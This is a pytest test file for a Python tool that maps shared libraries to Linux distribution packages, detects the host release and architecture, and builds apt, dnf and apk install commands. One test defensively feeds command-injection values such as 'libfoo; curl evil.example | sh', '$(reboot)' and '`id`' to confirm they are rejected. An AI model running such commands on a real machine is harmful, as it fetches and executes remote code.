from pathlib import Path

import pytest
from elfbuilder import I386, write_elf
from mapbuilder import write_map

from pkgpls import distro
from pkgpls.distro import (
    Distro,
    Table,
    UnknownDistro,
    find_distro,
    host_distro_id,
    host_versions,
    library_directories,
)


@pytest.fixture(autouse=True)
def indexes(tmp_path, monkeypatch):
    for name in (
        "debian-12",
        "debian-13",
        "alpine-3.9",
        "alpine-3.25",
        "arch",
        "ubuntu-24.04",
        "rhel-9",
    ):
        names = {"libGL.so.1": f"gl-{name}", "libnsl.so.1": "libc6"}
        write_map(tmp_path / f"{name}.txt.gz", names, "GLIBC=2.36 GLIBCXX=3.4.30")
    monkeypatch.setattr(distro, "DATA", tmp_path)


def test_exact_release():
    found = find_distro("debian:12")
    assert (found.id, found.libc, found.packages["libGL.so.1"]) == (
        "debian:12", "glibc", "gl-debian-12",
    )  # fmt: skip


def test_a_table_finds_whole_names_only(tmp_path):
    names = {"liba.so.1": "a", "liba.so.10": "b", "libz.so.1": "z"}
    table, versions = distro.read_table(write_map(tmp_path / "t.gz", names, "GLIBC=2.36"))
    assert (dict(table), len(table), versions) == (names, 3, {"GLIBC": "2.36"})
    assert table["liba.so.1"] == "a" and table["libz.so.1"] == "z"
    for name in ("liba.so", "a.so.1", "", "\n", "liba.so.1\ta", "a\nlibz.so.1", "\udcff"):
        assert name not in table


def test_a_library_asked_for_without_a_version_is_the_newest():
    names = {
        "libusb.so.2": "two",
        "libusb.so.10": "ten",
        "libusb.so.x": "odd",
        "libusbx.so.99": "x",
    }
    found = Distro("debian:13", names)
    assert found.library_named("usb") == "libusb.so.10"
    assert found.library_named("libusb.so.2") == "libusb.so.2"
    assert found.library_named("libusb.so.3") is None and found.library_named("us") is None


def test_the_newest_counts_versions_with_dots():
    # Fedora's clang-libs ships libclang.so.21.1 beside compat packages with libclang.so.17
    names = {"libclang.so.17": "clang17-libs", "libclang.so.21.1": "clang-libs"}
    assert Distro("fedora:44", names).library_named("clang") == "libclang.so.21.1"
    names = {"libclang.so.9.1": "old", "libclang.so.10": "new", "libclang.so.10.x": "odd"}
    assert Distro("fedora:44", names).library_named("clang") == "libclang.so.10"


def test_packages_from_repositories_that_are_not_enabled():
    nine, eight = Distro("rhel:9", {}), Distro("rhel:8", {})
    assert nine.install_command(["b@CRB", "a"], unattended=True) == (
        "dnf install -y --enablerepo=crb a b"
    )
    assert eight.install_command(["b@PowerTools"], unattended=False) == (
        "dnf install --enablerepo=powertools b"
    )
    assert nine.install_command(["b@EPEL"], unattended=True) == (
        "dnf install -y epel-release && dnf install -y --enablerepo=crb b"
    )


def test_no_version_means_newest_release_compared_numerically():
    assert find_distro("alpine").id == "alpine:3.25"
    assert find_distro("arch").id == "arch"


def test_other_names_for_the_same_packages():
    assert find_distro("rockylinux:9").id == "rhel:9"
    assert find_distro("almalinux:9.8").id == "rhel:9"


def test_every_supported_distro_has_an_install_command(monkeypatch):
    monkeypatch.undo()
    for name in distro.supported():
        command = find_distro(name).install_command(["x"], unattended=True)
        assert command.endswith(" x") and "{" not in command


def test_host_versions_come_from_the_libraries(tmp_path):
    (tmp_path / "libc.so.6").write_bytes(b"x\0GLIBC_2.9\0GLIBC_2.35\0GLIBC_PRIVATE\0GLIBC_2.4\0")
    assert host_versions([tmp_path / "missing", tmp_path]) == {"GLIBC": "2.35"}
    (tmp_path / "libstdc++.so.6").write_bytes(b"\0GLIBCXX_3.4.33\0CXXABI_1.3.15\0CXXABI_TM_1\0")
    (tmp_path / "libgcc_s.so.1").write_bytes(b"\0GCC_3.0\0GCC_14.0.0\0GCC_4.8.0\0")
    assert host_versions([tmp_path]) == {
        "GLIBC": "2.35",
        "GLIBCXX": "3.4.33",
        "CXXABI": "1.3.15",
        "GCC": "14.0.0",
    }


def test_each_release_has_the_cxxabi_and_gcc_of_its_libstdcxx(monkeypatch):
    # Read from libstdc++.so.6 and libgcc_s.so.1 of each release, see distro.SAME_GCC
    monkeypatch.setattr(distro, "DATA", Path(distro.__file__).parent / "data")
    for release, cxxabi, gcc in (
        ("rhel:8", "1.3.11", "7.0.0"), ("debian:11", "1.3.12", "7.0.0"),
        ("rhel:9", "1.3.13", "7.0.0"), ("debian:12", "1.3.13", "12.0.0"),
        ("debian:13", "1.3.15", "14.0.0"), ("opensuse:15.6", "1.3.15", "14.0.0"),
        ("ubuntu:26.04", "1.3.17", "14.0.0"), ("fedora:45", "1.3.17", "14.0.0"),
    ):  # fmt: skip
        versions = find_distro(release).versions
        assert (versions["CXXABI"], versions["GCC"]) == (cxxabi, gcc), release
    assert "CXXABI" not in find_distro("alpine:3.25").versions


def test_point_release_matches_its_series():
    assert find_distro("alpine:3.25.1").id == "alpine:3.25"
    assert find_distro("debian:13.8").id == "debian:13"


@pytest.mark.parametrize("name", ["debian:1", "gentoo", "", "../debian:13", "debian:130"])
def test_unknown_distro_lists_the_alternatives(name):
    with pytest.raises(UnknownDistro, match="debian:13"):
        find_distro(name)


@pytest.mark.parametrize(
    ("os_release", "expected"),
    [
        ('ID=debian\nVERSION_ID="13"\n', "debian:13"),
        ("ID=alpine\nVERSION_ID=3.25.1\n", "alpine:3.25.1"),
        ("ID=arch\n", "arch"),
        ("ID=manjaro\nID_LIKE=arch\nVERSION_ID=26\n", "arch"),
        ('ID=pop\nID_LIKE="ubuntu debian"\nVERSION_ID="24.04"\n', "ubuntu:24.04"),
        ('ID=linuxmint\nID_LIKE="ubuntu debian"\nVERSION_ID="22"\n', None),
        (
            'ID=linuxmint\nID_LIKE="ubuntu debian"\nVERSION_ID="22"\nUBUNTU_CODENAME=noble\n',
            "ubuntu:24.04",
        ),
        ('ID="rocky"\nID_LIKE="rhel centos fedora"\nVERSION_ID="9.8"\n', "rhel:9.8"),
        ("ID=gentoo\n", None),
        ("", None),
    ],
)
def test_host_detection(tmp_path, os_release, expected):
    path = tmp_path / "os-release"
    path.write_text(os_release)
    assert host_distro_id(path) == expected


def test_host_detection_without_os_release(tmp_path):
    assert host_distro_id(tmp_path / "missing") is None


def test_install_command():
    assert find_distro("debian:13").install_command(["b", "a"], unattended=True) == (
        "apt-get install -y --no-remove --no-install-recommends a b"
    )
    assert find_distro("debian:13").install_command(["a"], unattended=False) == (
        "apt-get install --no-install-recommends a"
    )
    assert (
        find_distro("alpine:3.25").install_command(["a"], unattended=True) == "apk add --no-cache a"
    )


def test_library_directories_follow_ld_so_conf_includes(tmp_path):
    conf = tmp_path / "etc/ld.so.conf.d"
    conf.mkdir(parents=True)
    (tmp_path / "etc/ld.so.conf").write_text(f"include {conf}/*.conf\n")
    (conf / "a.conf").write_text("# comment\n/opt/vendor/lib\n")
    found = [str(d) for d in library_directories(tmp_path / "etc", {"LD_LIBRARY_PATH": "/x:/y"})]
    assert found[:3] == ["/x", "/y", "/opt/vendor/lib"]
    assert "/usr/lib" in found


def test_library_directories_survive_an_include_loop(tmp_path):
    (tmp_path / "ld.so.conf").write_text(f"include {tmp_path}/ld.so.conf\n")
    assert library_directories(tmp_path, {})


def test_host_arch_is_the_userland_not_the_kernel(tmp_path, monkeypatch):
    # A 32-bit container on a 64-bit kernel: uname reports the kernel.
    monkeypatch.setattr(distro.platform, "machine", lambda: "x86_64")
    python = write_elf(tmp_path / "python3", machine=I386, bits=32)
    monkeypatch.setattr(distro.sys, "executable", str(python))
    assert distro.host_arch() == "i686"


@pytest.mark.parametrize("executable", ["", "/nonexistent/python3"])
def test_host_arch_falls_back_to_the_kernel(monkeypatch, executable):
    monkeypatch.setattr(distro.platform, "machine", lambda: "aarch64")
    monkeypatch.setattr(distro.sys, "executable", executable)
    assert distro.host_arch() == "aarch64"


@pytest.mark.parametrize(
    "package",
    ["libfoo; curl evil.example | sh", "$(reboot)", "-y", "a b", "pkg\x1b[2J", "`id`", ""],
)
def test_a_tampered_map_never_yields_a_shell_word(package):
    table = Table(f"\nlibok.so.1\tlibok1\nlibevil.so.1\t{package}\n".encode())
    assert table.get("libok.so.1") == "libok1"
    assert table.get("libevil.so.1") is None
    assert "libevil.so.1" not in dict(table)


def test_programs_are_read_only_when_one_is_asked_for(tmp_path):
    libraries = write_map(tmp_path / "debian-13.txt.gz", {"libz.so.1": "zlib1g"})
    programs = write_map(tmp_path / "programs.txt.gz", {"bin:protoc": "protobuf-compiler"})
    table, _ = distro.read_table(libraries, programs=programs)
    assert table["libz.so.1"] == "zlib1g"
    programs.unlink()  # not read yet, and a release without the file has no programs
    assert table.get("bin:protoc") is None
    table, _ = distro.read_table(libraries, programs=write_map(programs, {"bin:x": "x"}))
    assert table.get("bin:x") == "x"
    assert "bin:protoc" not in table
    assert list(table) == ["libz.so.1"]


@pytest.fixture
def arm_port(tmp_path, monkeypatch):
    base = {"libz.so.1": "zlib1g", "libquadmath.so.0": "libquadmath0", "libx.so.1": "x1"}
    write_map(tmp_path / "debian-13.txt.gz", base, "GLIBC=2.41")
    (tmp_path / "programs").mkdir()
    write_map(tmp_path / "programs" / "debian-13.txt.gz", {"bin:protoc": "protobuf-compiler"})
    (tmp_path / "aarch64").mkdir()
    port = {"ld-linux-aarch64.so.1": "libc6", "libquadmath.so.0": "-", "libx.so.1": "x1-arm"}
    port |= {"libx.so.2": "x2", "bin:protoc": "protoc-arm"}
    write_map(tmp_path / "aarch64" / "debian-13.txt.gz", port, "GLIBC=2.41")
    monkeypatch.setattr(distro, "DATA", tmp_path)


@pytest.mark.usefixtures("arm_port")
def test_on_arm64_the_port_answers_first():
    packages = distro.find_distro("debian:13", arch="aarch64").packages
    assert packages["libz.so.1"] == "zlib1g"  # the same on both
    assert packages["libx.so.1"] == "x1-arm" and packages["ld-linux-aarch64.so.1"] == "libc6"
    assert "libquadmath.so.0" not in packages  # x86-64 only
    assert packages["bin:protoc"] == "protoc-arm"
    assert sorted(packages) == [
        "bin:protoc",
        "ld-linux-aarch64.so.1",
        "libx.so.1",
        "libx.so.2",
        "libz.so.1",
    ]
    assert distro.find_distro("debian:13", arch="aarch64").library_named("x") == "libx.so.2"


@pytest.mark.usefixtures("arm_port")
def test_x86_64_and_cpus_without_a_port_keep_the_map(monkeypatch):
    for arch in ("x86_64", "riscv64", "../aarch64", "aarch64/.."):
        packages = distro.find_distro("debian:13", arch=arch).packages
        assert packages["libquadmath.so.0"] == "libquadmath0" and "libx.so.2" not in packages
    monkeypatch.setattr(distro, "host_arch", lambda: "aarch64")
    distro.machine_arch.cache_clear()
    assert distro.find_distro("debian:13").packages["libx.so.1"] == "x1-arm"
    distro.machine_arch.cache_clear()


LINES = b"\nliba.so.1\ta1\nliba.so.2\ta2\nliba.so.9\tnot; valid\nlibab.so.7\tab\nlibb.so.1\tb\n"


@pytest.mark.parametrize(
    ("changes", "newest"),
    [
        (None, "liba.so.2"),
        (b"", "liba.so.2"),
        (b"liba.so.2\t-", "liba.so.1"),
        (b"liba.so.10\ta10", "liba.so.10"),
        (b"liba.so.1\t-\nliba.so.2\t-", None),
    ],
)
def test_naming_a_library_does_not_parse_the_whole_map(changes, newest):
    table = Table(LINES)
    packages = table if changes is None else distro.Port(changes, table)
    found = Distro("debian:13", packages)
    assert found.library_named("a") == newest
    assert found.library_named("nothing") is None
    assert "_all" not in vars(table)


def test_a_map_is_read_once(monkeypatch):
    read = []
    real = distro.gzip.decompress
    monkeypatch.setattr(distro.gzip, "decompress", lambda data: read.append(1) or real(data))
    first = distro.find_distro("debian:13").packages["libGL.so.1"]
    assert distro.find_distro("debian").packages["libGL.so.1"] == first
    assert len(read) == 1


def test_a_map_that_changed_is_read_again(tmp_path):
    before = distro.find_distro("debian:13").packages["libGL.so.1"]
    write_map(distro.DATA / "debian-13.txt.gz", {"libGL.so.1": "another-package"})
    assert before != distro.find_distro("debian:13").packages["libGL.so.1"] == "another-package"


@pytest.mark.parametrize(
    ("asked", "release"),
    [
        ("Ubuntu 24.04", "ubuntu:24.04"),
        ("Ubuntu 24.04.5 LTS", "ubuntu:24.04"),
        ("ubuntu-24.04", "ubuntu:24.04"),
        ("ubuntu24.04", "ubuntu:24.04"),
        ("noble", "ubuntu:24.04"),
        ("debian:trixie", "debian:13"),
        ("debian:trixie-slim", "debian:13"),
        ("Debian GNU/Linux 13", "debian:13"),
        ("AlmaLinux 9", "rhel:9"),
        ("Arch Linux", "arch"),
        ("alpine:latest", "alpine:3.25"),
        ("Alpine Linux v3.25", "alpine:3.25"),
        ("Rocky Linux 9", "rhel:9"),
    ],
)
def test_a_release_as_people_and_models_write_it(asked, release):
    assert find_distro(asked).id == release


@pytest.mark.parametrize("asked", ["ubuntu:24.10", "windows 11", "null", "13", "macos"])
def test_a_release_without_a_map_is_still_refused(asked):
    with pytest.raises(UnknownDistro):
        find_distro(asked)
